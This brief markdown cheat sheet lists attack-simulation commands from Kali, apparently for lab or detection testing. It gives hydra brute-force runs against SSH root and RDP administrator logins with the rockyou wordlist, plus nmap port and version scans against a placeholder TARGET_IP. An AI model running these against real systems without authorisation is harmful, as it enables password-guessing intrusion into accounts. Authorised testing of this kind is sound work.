# Attack Simulation Commands (from Kali)

## SSH Brute Force
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://TARGET_IP

## Port Scan
nmap -sS -p- TARGET_IP
nmap -sV -T4 TARGET_IP

## RDP Brute Force
hydra -l administrator -P /usr/share/wordlists/rockyou.txt rdp://TARGET_IP
